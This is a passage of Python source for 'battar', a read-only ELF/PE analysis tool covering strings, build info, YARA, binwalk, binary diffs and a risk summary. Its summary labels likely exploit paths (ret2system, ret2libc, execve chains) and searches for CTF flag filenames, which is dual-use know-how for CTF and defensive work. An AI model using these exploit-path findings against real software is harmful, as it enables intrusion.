    """Back-compatible wrapper: analyze + update `summary` + (optional) render."""
    matches = analyze_interesting_strings(rows)
    update_summary_interesting_strings(summary, matches)
    if render:
        render_interesting_strings(matches, args)
    return matches



def analyze_build_info_elf(path, elf):
    """No rendering. Returns `(comment, build_id)`. `.comment` read; `file` BuildID queried
    (read-only; optional; failure -> None). Same info as rendering; no `summary`."""
    comment = None
    try:
        sec = elf.get_section_by_name(".comment")
        if sec is not None:
            comment = sec.data().decode(errors="ignore").replace("\x00", " | ").strip(" |")
    except Exception:
        pass

    build_id = None
    try:
        out = subprocess.run(
            ["file", path],
            capture_output=True,
            text=True,
            timeout=5,
            stdin=subprocess.DEVNULL,
            check=False,
            shell=False,
            errors="replace",
        ).stdout or ""
        m = re.search(r"BuildID\[\w+\]=([0-9a-fA-F]+)", out)
        if m:
            build_id = m.group(1)
    except Exception:
        pass

    return {"comment": comment, "build_id": build_id}


def render_build_info_elf(result):
    """Rendering only. Same output as `show_build_info_elf(render=True)`; prints; no analysis."""
    banner("BUILD INFO")
    comment = result["comment"]
    if comment:
        kv("Compiler", comment)
    else:
        kv("Compiler", "Unknown (no .comment section)", C.YELLOW)
        note("Likely stripped, or built with a toolchain that doesn't emit this section")
    build_id = result["build_id"]
    kv("Build ID", build_id if build_id else "Not present", C.CYAN if build_id else C.YELLOW)


def show_build_info_elf(path, elf, *, render=True):
    """Back-compatible wrapper: analyze + (optional) render."""
    result = analyze_build_info_elf(path, elf)
    if render:
        render_build_info_elf(result)
    return result



def show_build_info_pe(pe):
    banner("BUILD INFO")
    ts = pe.FILE_HEADER.TimeDateStamp
    try:
        dt = datetime.fromtimestamp(ts, tz=timezone.utc)
        kv("Compile Timestamp", f"{dt.strftime('%Y-%m-%d %H:%M:%S')} UTC (raw 0x{ts:x})", C.CYAN)
        note("A timestamp far in the past/future can mean it was deliberately altered to mislead analysts")
    except (OverflowError, OSError, ValueError):
        kv("Compile Timestamp", f"raw 0x{ts:x} (out of range, likely zeroed/faked)", C.YELLOW)

    kv("Linker Version", f"{pe.OPTIONAL_HEADER.MajorLinkerVersion}.{pe.OPTIONAL_HEADER.MinorLinkerVersion}")

    pdb_path = None
    if hasattr(pe, "DIRECTORY_ENTRY_DEBUG"):
        for dbg in pe.DIRECTORY_ENTRY_DEBUG:
            entry = getattr(dbg, "entry", None)
            name = getattr(entry, "PdbFileName", None) if entry else None
            if name:
                pdb_path = name.decode(errors="ignore").rstrip("\x00")
                break
    if pdb_path:
        kv("PDB Path", pdb_path, C.CYAN)
        note("Leaks the original build machine's path/username — useful for attribution")
    else:
        kv("PDB Path", "Not present / stripped")


# PE helpers extracted to src/battar/formats/pe/extras.py; re-exported.
from battar.formats.pe.extras import (  # noqa: E402,F401
    pe_entry_point_bytes,
    pe_is_dotnet,
    pe_overlay_info,
    pe_resource_scan,
    pe_section_perms,
    pe_tls_callback_count,
)


def resolve_symbol(addr, funcs):
    """Find which function (if any) contains addr, and the offset into it — GDB style."""
    if not funcs:
        return None, None
    for name, f in funcs.items():
        size = f.size if f.size else 1
        if f.address <= addr < f.address + size:
            return name, addr - f.address
    return None, None


def addr_line(addr, name, color=C.CYAN, bits=64, funcs=None):
    width = 8 if bits == 32 else 16
    addr_str = f"0x{addr:0{width}x}"

    fname, offset = resolve_symbol(addr, funcs)
    if fname:
        addr_str += f" <{fname}+0x{offset:x}>"

    styled = f"{C.BOLD}{color}{addr_str}{C.RESET}"
    col_width = 34  # fixed visual column so annotated/plain addresses both align reasonably
    plain_len = len(addr_str)
    fill = " " * max(1, col_width - plain_len)
    print(f"  {styled}{fill}{C.BOLD}{name}{C.RESET}")


_DETECT_PREFIX_BYTES = 64
_PE_E_LFANEW_OFFSET = 0x3C
_MAX_DECLARED_PE_OFFSET = 1 * 1024 * 1024  # bounded; don't scan the whole file


def _pe_signature_at_declared_offset(path, header: bytes) -> bool:
    """Check `PE\\0\\0` at `e_lfanew`, reading at most four more bytes.

    Never scans the file, never executes it, and rejects nonsensical offsets.
    Failure (truncation, unreadable seek, nonsense header) is simply no match.
    """
    if len(header) < _PE_E_LFANEW_OFFSET + 4:
        return False
    pe_offset = int.from_bytes(header[_PE_E_LFANEW_OFFSET:_PE_E_LFANEW_OFFSET + 4], "little")
    if pe_offset <= 0 or pe_offset > _MAX_DECLARED_PE_OFFSET:
        return False
    try:
        if os.path.getsize(path) < pe_offset + 4:
            return False
        with open(path, "rb") as f:
            f.seek(pe_offset)
            return f.read(4) == b"PE\x00\x00"
    except (OSError, ValueError):
        return False


def _optional_magic_format(path) -> str | None:
    """Optional `python-magic` enhancement; absent/broken libmagic changes nothing."""
    try:
        import magic  # type: ignore[import-not-found]
    except Exception:
        return None
    try:
        described = magic.from_file(os.fsdecode(os.fspath(path)))
        if isinstance(described, bytes):
            described = described.decode("utf-8", "replace")
        normalized = str(described or "").lower()
    except Exception:
        return None

    if normalized.startswith("elf") or " elf " in normalized or "elf 32-bit" in normalized or "elf 64-bit" in normalized:
        return "ELF"
    pe_markers = (
        "pe32", "pe32+", "pe32 plus", "ms-dos executable", "ms-dos binary",
        "microsoft portable executable", "mono/.net assembly", "mono/.net", ".net assembly",
    )
    if any(marker in normalized for marker in pe_markers):
        return "PE"
    return None


def detect_filetype(path):
    """ELF / PE / UNKNOWN by bounded byte checks; malformed `MZ` still routes to PE.

    Checks in order: 4-byte ELF magic; `MZ`; PE `PE\\0\\0` at a bounded
    `e_lfanew`; optional `python-magic` description. The target is read only;
    no format check needs more than a short prefix plus, at most, four bytes at
    the declared PE header location. Truncated/malformed supported containers
    are still handed to their analyzer (which reports `MalformedBinaryError`);
    anything unrecognized is UNKNOWN.
    """
    with open(path, "rb") as f:
        header = f.read(_DETECT_PREFIX_BYTES)

    if header[:4] == b"\x7fELF":
        return "ELF"
    if header[:2] == b"MZ":
        return "PE"
    if _pe_signature_at_declared_offset(path, header):
        return "PE"

    optional_format = _optional_magic_format(path)
    if optional_format in ("ELF", "PE"):
        return optional_format
    return "UNKNOWN"


def _file_description(output, path):
    """The description `file` printed after the echoed-path `: ` prefix.

    `file` emits `"<echoed-path>: <description>"`. Splitting on the first `:`
    breaks on names containing `:`, so the echoed prefix is removed using the
    path that was actually passed; matching a bare `: ` separator is only a
    fallback for output whose prefix doesn't match, never a bare `:`. Unknown
    output is returned unchanged.
    """
    text = (output or "").strip()
    if not text:
        return text

    resolved = Path(path).resolve()
    echoed_candidates = {
        str(path),
        os.fsdecode(os.fspath(path)),
        str(resolved),
        os.fsdecode(os.fspath(resolved)),
    }
    for echoed in echoed_candidates:
        if echoed and text.startswith(echoed + ":"):
            return text[len(echoed) + 1:].strip()

    if ": " in text:
        return text.split(": ", 1)[1].strip()
    return text


def get_file_info(path):
    banner("FILE INFO")
    try:
        out = (subprocess.run(
            ["file", path],
            capture_output=True,
            text=True,
            timeout=5,
            stdin=subprocess.DEVNULL,
            check=False,
            shell=False,
            errors="replace",
        ).stdout or "").strip()
        kv("Type", _file_description(out, path))
    except FileNotFoundError:
        kv("Type", "[!] 'file' utility not found on this system", C.RED)
    except subprocess.TimeoutExpired:
        kv("Type", "[!] 'file' utility timed out", C.RED)
    except OSError:
        kv("Type", "[!] 'file' utility could not be run", C.RED)

    size = os.path.getsize(path)
    kv("Size", f"{size:,} bytes ({size / 1024:.1f} KB)")
    kv("Path", str(Path(path).resolve()))


# `extract_strings` extracted to `src/battar/analysis/strings.py`.




def find_flag_filename(path, elf, min_len=3):
    """Look for a CTF-style 'flag' filename string in the binary and resolve
    its real virtual address (not just the raw file offset)."""
    try:
        rows = extract_strings(path, min_len=min_len)
    except Exception:
        logger.debug("flag-filename string extraction failed for %s", path, exc_info=True)
        return None, None
    candidates = sorted(
        (text for _, text in rows if len(text) <= 40 and FLAG_FILENAME_PATTERN.search(text)),
        key=len,
    )
    for text in candidates:
        for needle in (text.encode() + b"\x00", text.encode()):
            try:
                addr = next(elf.search(needle))
                return addr, text
            except StopIteration:
                continue
    return None, None


def analyze_strings(rows):
    """Pure. Shape output rows; no rendering. `show_strings` consumes this."""
    return list(rows)


def render_strings(rows, args):
    """Rendering only. Same output as `show_strings(render=True)`; prints; no summary."""
    banner("STRINGS")
    if not rows:
        print(f"  {C.YELLOW}No printable strings found (min length {args.min_len}){C.RESET}")
        return

    total = len(rows)
    shown = rows if args.all else rows[:args.limit]
    print(f"  {C.BOLD}{'Offset':<14}{'String'}{C.RESET}")
    print(f"  {C.GRAY}{'-' * 60}{C.RESET}")
    for offset, text in shown:
        display = text if len(text) <= 100 else text[:97] + "..."
        print(f"  {C.BOLD}{C.CYAN}0x{offset:08x}{C.RESET}    {C.BOLD}{display}{C.RESET}")
    if not args.all and total > args.limit:
        remaining_note(total - args.limit, args.limit)
    note(f"min length: {args.min_len} (use --min-len N to change)")


def show_strings(rows, args, *, render=True):
    """Back-compatible wrapper: analyze + (optional) render."""
    result = analyze_strings(rows)
    if render:
        render_strings(result, args)
    return result



# ───────────────────────────── ELF ─────────────────────────────

# ───────────────────────────── PE ─────────────────────────────


# ───────────────────────────── MAIN ─────────────────────────────

# compute_risk_verdict -> src/battar/reporting/legacy.py::compute_risk_verdict.
from battar.reporting.legacy import compute_risk_verdict  # noqa: E402,F401


# build_json_report -> src/battar/reporting/legacy.py::build_legacy_json.
from battar.reporting.legacy import (
    build_legacy_json,
    build_json_report,
    build_legacy_json_from_result,
    summary_to_analysis_result,
)  # noqa: E402,F401


# Optional external analyzer integrations (item 5/6; never required).
from battar.integrations import run_binwalk, run_yara  # noqa: E402,F401


def render_yara(results, limit=25, all=False):
    """Render `run_yara` results; `None` means unavailable, `[]` means no match."""
    banner("YARA RULES")
    if results is None:
        print(f"  {C.YELLOW}YARA scan unavailable (no `yara`, no rules, or scan failed); skipped{C.RESET}")
        print()
        return
    if not results:
        print(f"  {C.GREEN}Rules were applied; no matching rules{C.RESET}")
        print()
        return
    shown = results if all else results[:limit]
    for match in shown:
        source = match.get("rule_file") or match.get("source") or ""
        print(f"  {C.BOLD}{match.get('rule', match.get('name', '?'))}{C.RESET}  {C.GRAY}{source}{C.RESET}")
    if not all and len(results) > limit:
        remaining_note(len(results) - limit, limit)
    print()
    note("Rule match reports presence of a signature match, not safety, vulnerability, or correctness")


def show_yara(path, rules_dir, args=None, *, render=True):
    results = run_yara(path, rules_dir)
    if render:
        render_yara(
            results,
            limit=getattr(args, "limit", 25) if args is not None else 25,
            all=getattr(args, "all", False) if args is not None else False,
        )
    return results


def render_binwalk(results, extract_dir=None):
    """Render raw read-only binwalk output; `None` means unavailable."""
    banner("EMBEDDED DATA (binwalk)")
    if results is None:
        print(f"  {C.YELLOW}binwalk scan/extraction unavailable; skipped{C.RESET}")
        print()
        return
    if not results:
        print(f"  {C.GREEN}binwalk ran; no embedded-data findings reported{C.RESET}")
    else:
        for line in results:
            print(f"  {line}")
    print()
    if extract_dir:
        print(f"  {C.BOLD}Extraction output dir{C.RESET}  {extract_dir}")
        print(f"  {C.YELLOW}Carved files are for separate manual review; nothing extracted is executed{C.RESET}")
    print()


def show_binwalk(path, extract_dir, args=None, *, render=True):
    results = run_binwalk(path, extract_dir=extract_dir)
    if render:
        render_binwalk(results, extract_dir=extract_dir)
    return results


def show_summary(summary):
    banner("RISK SUMMARY")

    fmt = summary.get("format", "?")
    print(f"  {C.BOLD}{C.GRAY}{'Format':<18}{C.RESET}{C.BOLD}{C.BLUE}{fmt}{C.RESET}")

    if fmt == "ELF":
        checks = [
            ("NX", summary.get("nx"), 2),
            ("PIE", summary.get("pie"), 1),
            ("Canary", summary.get("canary"), 2),
        ]
        for label, enabled, penalty in checks:
            mark = f"{C.GREEN}✓ Enabled{C.RESET}" if enabled else f"{C.RED}✗ Disabled{C.RESET}"
            print(f"  {C.BOLD}{C.GRAY}{label:<18}{C.RESET}{mark}")
        relro = summary.get("relro")
        if relro is not None:
            relro_color = C.GREEN if relro == "Full" else (C.YELLOW if relro == "Partial" else C.RED)
            print(f"  {C.BOLD}{C.GRAY}{'RELRO':<18}{C.RESET}{relro_color}{relro}{C.RESET}")
        if summary.get("stripped"):
            print(f"  {C.BOLD}{C.GRAY}{'Stripped':<18}{C.RESET}{C.YELLOW}Yes{C.RESET}")

    elif fmt == "PE":
        checks = [
            ("ASLR", summary.get("aslr"), 1),
            ("DEP/NX", summary.get("dep"), 2),
            ("CFG", summary.get("cfg"), 1),
        ]
        for label, enabled, penalty in checks:
            mark = f"{C.GREEN}✓ Enabled{C.RESET}" if enabled else f"{C.RED}✗ Disabled{C.RESET}"
            print(f"  {C.BOLD}{C.GRAY}{label:<18}{C.RESET}{mark}")
        if summary.get("is_dotnet") is not None:
            print(f"  {C.BOLD}{C.GRAY}{'.NET/CLR':<18}{C.RESET}"
                  f"{C.CYAN if summary['is_dotnet'] else C.RESET}"
                  f"{'Yes' if summary['is_dotnet'] else 'No'}{C.RESET}")

    if "entropy" in summary:
        overall = summary["entropy"]
        print(f"  {C.BOLD}{C.GRAY}{'Entropy':<18}{C.RESET}{entropy_bar(overall, width=16)} "
              f"{overall:.2f}/8.00")

    if "packer_name" in summary:
        name = summary.get("packer_name")
        band = summary.get("packer_band", "NONE")
        color = {"HIGH": C.RED, "MEDIUM": C.YELLOW, "LOW": C.RESET, "NONE": C.GREEN}.get(band, C.RESET)
        label = f"{name} ({summary.get('packer_confidence', 0)}%)" if name else "None detected"
        print(f"  {C.BOLD}{C.GRAY}{'Packer/Protector':<18}{C.RESET}{color}{label}{C.RESET}")
    elif "packer_findings" in summary:
        count = summary["packer_findings"]
        color = C.RED if count else C.GREEN
        print(f"  {C.BOLD}{C.GRAY}{'Packer signals':<18}{C.RESET}{color}{count} finding(s){C.RESET}")

    if summary.get("overlay_size", 0) > 4096:
        print(f"  {C.BOLD}{C.GRAY}{'Overlay':<18}{C.RESET}{C.YELLOW}{summary['overlay_size']:,} bytes{C.RESET}")
    if "has_signature" in summary:
        sig = summary["has_signature"]
        print(f"  {C.BOLD}{C.GRAY}{'Digital Signature':<18}{C.RESET}"
              f"{C.GREEN if sig else C.YELLOW}{'Present' if sig else 'Absent'}{C.RESET}")
    if summary.get("tls_callbacks", 0) > 0:
        print(f"  {C.BOLD}{C.GRAY}{'TLS Callbacks':<18}{C.RESET}{C.YELLOW}{summary['tls_callbacks']}{C.RESET}")
    if "capa_count" in summary:
        count = summary["capa_count"]
        color = C.RED if count else C.GREEN
        print(f"  {C.BOLD}{C.GRAY}{'Capa matches':<18}{C.RESET}{color}{count} capability(ies){C.RESET}")

    if "dangerous_count" in summary:
        count = summary["dangerous_count"]
        top = summary.get("dangerous_top")
        color = C.GREEN if count == 0 else C.RED
        extra = f"  (highest: {badge(top)})" if top else ""
        print(f"  {C.BOLD}{C.GRAY}{'Dangerous funcs':<18}{C.RESET}{color}{count} found{C.RESET}{extra}")

    if "interesting_count" in summary:
        count = summary["interesting_count"]
        color = C.YELLOW if count else C.GREEN
        print(f"  {C.BOLD}{C.GRAY}{'Interesting hits':<18}{C.RESET}{color}{count} flagged{C.RESET}")

    if "exploit_strategy" in summary:
        strat = summary["exploit_strategy"]
        label = {"A": "ret2system (direct, no leak)", "B": "ret2libc (leak needed)",
                  "C": "execve syscall chain", "D": "open/read/write flag chain",
                  None: "none found"}.get(strat, "none found")
        color = C.RED if strat == "A" else (C.YELLOW if strat in ("B", "C", "D") else C.GREEN)
        print(f"  {C.BOLD}{C.GRAY}{'Exploit path':<18}{C.RESET}{color}{label}{C.RESET}")

    score, verdict = compute_risk_verdict(summary)
    vcolor = {"LOW": C.GREEN, "MEDIUM": C.YELLOW, "HIGH": C.RED}[verdict]

    print(f"\n  {C.BOLD}{C.GRAY}{'Overall verdict':<18}{C.RESET}{C.BOLD}{vcolor}[ {verdict} RISK ]{C.RESET}")
    note("Score only reflects the sections you actually ran — add --section entropy packer "
         "dangerous interesting for a fuller picture")


from battar.cli_parsing import _positive_int  # noqa: E402,F401
from battar.cli_parsing import parse_args as _parse_args  # noqa: E402


def parse_args(argv=None):
    """Root compatibility wrapper around :mod:`battar.cli_parsing`."""
    from battar.analysis.plugins import registered_names

    return _parse_args(
        argv,
        all_sections=list(dict.fromkeys([*CLI_SECTIONS, *registered_names()])),
        default_limit=DEFAULT_LIMIT,
        version=__version__,
        dynamic_execution_flag=DYNAMIC_EXECUTION_FLAG,
    )


from battar.reporting.streaming import _TeeStream  # noqa: E402,F401


def _expand_batch_inputs(pattern) -> list[str]:
    """Expand a directory or glob into a stable, sorted list of readable files.

    No shell expansion, no target execution. `**` recursion is enabled; a plain
    directory scans recursively; symlinks are included only if `os.path.isfile`
    can read their target. Broken/unmatched patterns simply produce no files.
    """
    import glob as _glob

    pattern_text = os.fsdecode(os.fspath(pattern))
    if os.path.isdir(pattern_text):
        matches = _glob.glob(os.path.join(pattern_text, "**", "*"), recursive=True)
    else:
        matches = _glob.glob(pattern_text, recursive=True)
    files = {
        os.path.abspath(match)
        for match in matches
        if os.path.isfile(match)
    }
    return sorted(files)


def main(argv=None):
    supplied_args = list(sys.argv[1:] if argv is None else argv)
    if supplied_args and supplied_args[0] == "diff":
        return _main_diff(supplied_args[1:])

    args = parse_args(argv)
    _configure_debug_logging()
    if getattr(args, "batch", None):
        return _main_batch(args)
    return _main_single(args)


def _main_batch(args):
    """Batch driver over `_main_single`; one output document per input file.

    Adds no analysis. Per-file `SystemExit`/handled errors are contained so a
    malformed sample doesn't stop later files; processing continues; any failed
    file makes the batch exit 1. With `--json`, each file emits exactly one
    JSON document, streaming as it completes. Without `--json`, output is
    separated per file by `_main_single`'s normal rendering.
    """
    pattern = args.batch
    files = _expand_batch_inputs(pattern)
    output = sys.stdout

    if not files:
        if args.json:
            print(json.dumps({
                "error": f"no files matched: {pattern}",
                "error_type": "batch_no_matches",
                "error_code": "BATCH_NO_MATCHES",
            }, indent=2))
        else:
            print(f"{C.RED}[!] No files matched batch pattern: {pattern}{C.RESET}")
        raise SystemExit(1)

    any_failed = False
    for index, file_path in enumerate(files):
        per_file = argparse.Namespace(**vars(args))
        per_file.binary = file_path
        per_file.batch = None

        if not args.json:
            if index:
                print()
            print(f"{C.BOLD}{C.CYAN}=== Batch: {file_path} ==={C.RESET}")

        captured = io.StringIO()
        original_stdout = sys.stdout
        code = 0
        sys.stdout = captured
        try:
            try:
                _main_single(per_file)
            except SystemExit as e:
                if e.code is None:
                    code = 0
                elif isinstance(e.code, int):
                    code = e.code
                elif isinstance(e.code, str):
                    print(e.code)
                    code = 1
                else:
                    code = 1
            except Exception as e:  # _main_single handles normal failures; contain batch siblings
                print(json.dumps({
                    "error": str(e),
                    "error_type": "internal_error",
                    "error_code": type(e).__name__,
                }, indent=2) if args.json else f"{C.RED}[!] {e}{C.RESET}")
                code = 1
        except BaseException:
            rendered = captured.getvalue()
            if rendered:
                original_stdout.write(rendered)
                original_stdout.flush()
            raise
        finally:
            sys.stdout = original_stdout

        rendered = captured.getvalue()
        if rendered:
            if args.json:
                try:
                    document = json.loads(rendered)
                except ValueError:
                    pass
                else:
                    rendered = json.dumps(document, separators=(",", ":")) + "\n"
            output.write(rendered)
            output.flush()
        if code:
            any_failed = True

    if any_failed:
        raise SystemExit(1)


def _renderless_diff_args():
    return SimpleNamespace(
        all=True,
        limit=1000,
        min_len=4,
        auto_offset=False,
        auto_offset_timeout=5,
        allow_target_execution=False,
        json=False,
        yara_rules=None,
        extract_embedded=None,
        rop_goal="system",
        libc_db=None,
        libc_leak=[],
        report=None,
    )


def _diff_snapshot(path, format, *, min_len=4) -> dict:
    """Collect one read-only snapshot; reuse existing per-format analysis."""
    from battar.analysis.entropy import shannon_entropy

    path_text = str(path)
    abs_path = os.path.abspath(path_text)
    summary = {}
    args = _renderless_diff_args()
    args.min_len = min_len

    if format == "ELF":
        from pwn import ELF, context
        from battar.formats.elf.analyzer import analyze_elf

        context.log_level = "error"
        elf = ELF(abs_path, checksec=False)
        # Re-use protections + overall entropy from the existing analyzer.
        analyze_elf(abs_path, {"entropy"}, args, summary, render=False)
        sections = []
        try:
            for sec in elf.iter_sections():
                name = str(getattr(sec, "name", "") or "")
                try:
                    content = sec.data() or b""
                except Exception:
                    content = b""
                header = getattr(sec, "header", None)
                size = int(getattr(header, "sh_size", len(content)) or len(content)) if header is not None else len(content)
                address = int(getattr(header, "sh_addr", 0) or 0) if header is not None else 0
                raw_offset = int(getattr(header, "sh_offset", 0) or 0) if header is not None else 0
                sections.append({
                    "name": name,
                    "size": size,
                    "address": address,
                    "raw_offset": raw_offset,
                    "raw_size": size,
                    "entropy": shannon_entropy(content) if content else 0.0,
                    "content": bytes(content),
                })
        finally:
            # Pwntools doesn't expose a close on all versions; nothing is opened
            # by BattaR here that needs process cleanup; no target execution.
            pass
        imports = sorted(str(name) for name in (getattr(elf, "plt", {}) or {}).keys())
        symbols = getattr(elf, "symbols", {}) or {}
        imported_symbols = sorted(str(name) for name in symbols.keys() if str(name).endswith("@plt"))
        imports = sorted(set(imports + imported_symbols))
        protections = {key: summary.get(key) for key in ("nx", "pie", "canary", "relro", "stripped", "fortify")}
    elif format == "PE":
        import pefile
        from battar.formats.pe.analyzer import analyze_pe

        pe = pefile.PE(abs_path, fast_load=False)
        try:
            # `analyze_pe` prints; capture + discard inner rendering. No
            # `render=false` kwarg exists on PE. `sections={'entropy'}` avoids
            # optional tools/packer analysis; output isn't changed by `diff`.
            with contextlib.redirect_stdout(io.StringIO()):
                analyze_pe(abs_path, {"entropy"}, args, summary)
            sections = []
            for sec in pe.sections:
                name = _sec_name(sec)
                try:
                    content = sec.get_data() or b""
                except Exception:
                    content = b""
                sections.append({
                    "name": name,
                    "size": int(getattr(sec, "Misc_VirtualSize", 0) or len(content)),
                    "address": int(getattr(sec, "VirtualAddress", 0) or 0),
                    "raw_size": int(getattr(sec, "SizeOfRawData", 0) or 0),
                    "raw_offset": int(getattr(sec, "PointerToRawData", 0) or 0),
                    "virtual_size": int(getattr(sec, "Misc_VirtualSize", 0) or 0),
                    "characteristics": int(getattr(sec, "Characteristics", 0) or 0),
                    "entropy": shannon_entropy(content) if content else 0.0,
                    "content": bytes(content),
                })

            imports = []
            for dll in getattr(pe, "DIRECTORY_ENTRY_IMPORT", []) or []:
                library = _name(getattr(dll, "dll", None))
                for imp in getattr(dll, "imports", []) or []:
                    symbol = _name(getattr(imp, "name", None))
                    if not symbol:
                        ordinal = getattr(imp, "ordinal", None)
                        symbol = f"ordinal_{ordinal}" if ordinal is not None else ""
                    if symbol:
                        imports.append(f"{library}!{symbol}" if library else symbol)
            imports.sort()

            optional = pe.OPTIONAL_HEADER
            dll_char = int(getattr(optional, "DllCharacteristics", 0) or 0)
            is_64 = int(getattr(optional, "Magic", 0) or 0) == 0x20B
            protections = {
                "aslr": bool(dll_char & 0x0040),
                "dep": bool(dll_char & 0x0100),
                "cfg": bool(dll_char & 0x4000),
                "high_entropy": bool(dll_char & 0x0020) if is_64 else None,
                "no_seh": bool(dll_char & 0x0400),
                "machine": "x64" if is_64 else "x86",
                # Populated by existing analyzer summary as well.
                **{key: summary.get(key) for key in ("aslr", "dep", "cfg") if key in summary},
            }
        finally:
            pe.close()
    else:
        msg = "unsupported format — only ELF and PE (exe) are supported"
        raise UnsupportedFormatError(msg)

    return {
        "path": abs_path,
        "format": format,
        "sections": sections,
        "imports": imports,
        "entropy": summary.get("entropy"),
        "protections": {key: value for key, value in protections.items() if value is not None},
        "summary": dict(summary),
    }


def _sec_name(sec) -> str:
    raw = getattr(sec, "Name", b"")
    if isinstance(raw, bytes):
        return raw.rstrip(b"\x00").decode("utf-8", "replace").strip("\x00")
    return str(raw or "").strip("\x00")


def render_diff(result, args=None):
    """Render `diff_snapshots`; complete lists, optional `--limit` display only if passed."""
    banner("BATTAR DIFF")
    fmt = result.get("format", {})
    print(f"  {C.BOLD}A{C.RESET}  {result.get('binary', {}).get('old_path')}")
    print(f"  {C.BOLD}B{C.RESET}  {result.get('binary', {}).get('new_path')}")
    print(f"  Format  {fmt.get('old')} → {fmt.get('new')}" + ("  (changed)" if fmt.get("changed") else ""))
    print()

    sections = result.get("sections", {})
    print(f"  {C.BOLD}Sections added{C.RESET}  {len(sections.get('added', []))}")
    for name in sections.get("added", []):
        print(f"    + {name}")
    print(f"  {C.BOLD}Sections removed{C.RESET}  {len(sections.get('removed', []))}")
    for name in sections.get("removed", []):
        print(f"    - {name}")
    print(f"  {C.BOLD}Sections changed{C.RESET}  {len(sections.get('changed', []))}")
    for section in sections.get("changed", []):
        print(f"    ~ {section['name']}  {section.get('metadata_changes', {})}")
    print(f"  {C.BOLD}Sections matched{C.RESET}  {len(sections.get('matched', []))}")
    print()

    imports = result.get("imports", {})
    print(f"  {C.BOLD}Imports added{C.RESET}  {len(imports.get('added', []))}")
    for name in imports.get("added", []):
        print(f"    + {name}")
    print(f"  {C.BOLD}Imports removed{C.RESET}  {len(imports.get('removed', []))}")
    for name in imports.get("removed", []):
        print(f"    - {name}")
    print()

    entropy = result.get("entropy", {})
    print(f"  {C.BOLD}Entropy{C.RESET}  old={entropy.get('old')}; new={entropy.get('new')}; delta={entropy.get('delta')}")
    print(f"  {C.BOLD}Protections changed{C.RESET}  {len(result.get('protections', {}))}")
    for key, change in result.get("protections", {}).items():
        print(f"    {key}: {change.get('old')!r} → {change.get('new')!r}")
    print()

    byte_diffs = result.get("byte_diffs", result.get("byte_level_diffs", []))
    print(f"  {C.BOLD}Byte-level diffs (name-matched sections only){C.RESET}  {len(byte_diffs)}")
    for section in byte_diffs:
        print(f"\n  Section {section['name']}; changed={section['changed_count']}; "
              f"old={section['old_size']}; new={section['new_size']}; no rename/move inference")
        for change in section.get("changes", []):
            old = "∅" if change.get("old") is None else f"0x{change['old']:02x}"
            new = "∅" if change.get("new") is None else f"0x{change['new']:02x}"
            print(f"    0x{change['offset']:x}: {old} → {new}")
    print()


def _main_diff(argv=None):
    parser = __import__("argparse").ArgumentParser(
        prog="battar diff",
        description="Structural + byte-level diff for two independently analyzed ELF/PE files",
    )
    parser.add_argument("file_a", help="Original read-only binary")
    parser.add_argument("file_b", help="Changed read-only binary")
    parser.add_argument("--json", action="store_true", help="Emit complete machine-readable diff")
    args = parser.parse_args(argv)
    _configure_debug_logging()

    try:
        if not os.path.isfile(args.file_a):
            raise BattaRFileNotFound(f"file not found: {args.file_a}")
        if not os.path.isfile(args.file_b):
            raise BattaRFileNotFound(f"file not found: {args.file_b}")

        format_a = detect_filetype(args.file_a)
        format_b = detect_filetype(args.file_b)
        snapshot_a = _diff_snapshot(args.file_a, format_a)
        snapshot_b = _diff_snapshot(args.file_b, format_b)
        from battar.analysis.binary_diff import diff_snapshots

        result = diff_snapshots(snapshot_a, snapshot_b)
    except (BattaRError, OSError, ValueError, TypeError) as e:
        error_type = type(e).__name__
        if isinstance(e, UnsupportedFormatError):
            error_type = "unsupported_format"
        elif isinstance(e, MalformedBinaryError):
            error_type = "malformed_binary"
        elif isinstance(e, (BattaRFileNotFound,)):
            error_type = "missing_file"
        payload = {"error": str(e), "error_type": error_type, "error_code": type(e).__name__.upper()}
        if args.json:
            print(json.dumps(payload, indent=2))
        else:
            print(f"{C.RED}[!] diff failed: {e}{C.RESET}")
        raise SystemExit(1)

    if args.json:
        print(json.dumps(result, indent=2))
    else:
        render_diff(result, args)


def _main_single(args):
    if not args.json:
        intro_banner()

    path = args.binary
    if not os.path.isfile(path):
        if args.json:
            print(json.dumps({"error": f"file not found: {path}",
                              "error_type": "missing_file", "error_code": "MISSING_FILE"}, indent=2))
        else:
            print(f"{C.RED}[!] File not found: {path}{C.RESET}")
        sys.exit(1)
    # readability
    try:
        with open(path, "rb"):
            pass
    except PermissionError as exc:
        if args.json:
            print(json.dumps({"error": f"permission denied reading {path}: {exc}",
                              "error_type": "permission_denied", "error_code": "PERMISSION_DENIED"}, indent=2))
        else:
            print(f"{C.RED}[!] Permission denied reading {path}: {exc}{C.RESET}")
        sys.exit(1)
    except OSError as exc:
        if args.json:
            print(json.dumps({"error": f"cannot read {path}: {exc}",
                              "error_type": "read_failed", "error_code": "READ_FAILED"}, indent=2))
        else:
            print(f"{C.RED}[!] Cannot read {path}: {exc}{C.RESET}")
        sys.exit(1)

    sections = set(args.section) if args.section else set(ALL_SECTIONS)

    real_stdout = sys.stdout
    anim = _CuttingAnimation(os.path.basename(path), real_stream=real_stdout)
    exit_code = None

    # A real (tempfile-backed) stream, not io.StringIO — pwntools needs a
    # genuine file descriptor (.fileno()) for some of its terminal setup.
    spool = tempfile.TemporaryFile(mode="w+", encoding="utf-8")
    summary = {}
    typed_result = None

    # Streaming, lifecycle-safe capture:
    #   * --json mode never lets inner output touch stdout; one JSON document at
    #     the end (or in place of output on error); inner output still spools.
    #   * non-JSON output is forwarded as it is produced when it can't corrupt
    #     an in-place animation (not a TTY); on an interactive TTY it keeps the
    #     previous buffered + cutting-animation presentation.
    #   * on any crash, partial output already produced is still emitted
    #     (replayed for buffered output; already streamed output is not repeated)
    #     and teardown always runs; nothing captured is silently dropped.
    streaming = not args.json and not real_stdout.isatty()
    capture = _TeeStream(spool, live=real_stdout if streaming else None)
    output_emitted = False

    def _replay_captured():
        """Replay spooled output once, in buffered non-JSON mode; no-op otherwise."""
        nonlocal output_emitted
        if output_emitted or args.json or streaming:
            return
        spool.seek(0)
        real_stdout.write(spool.read())
        real_stdout.flush()
        output_emitted = True

    if not args.json and not streaming:
        anim.start()
    try:
        try:
            with contextlib.redirect_stdout(capture):
                print(f"{C.BOLD}{C.YELLOW}battar — {os.path.basename(path)}{C.RESET}")

                get_file_info(path)

                ftype = detect_filetype(path)
                analysis_sections = set(sections)
                if "unpack" in analysis_sections:
                    # `unpack` depends on the already-existing packer verdict;
                    # request discovery only for this explicitly selected section.
                    analysis_sections.add("packer")
                if ftype == "ELF":
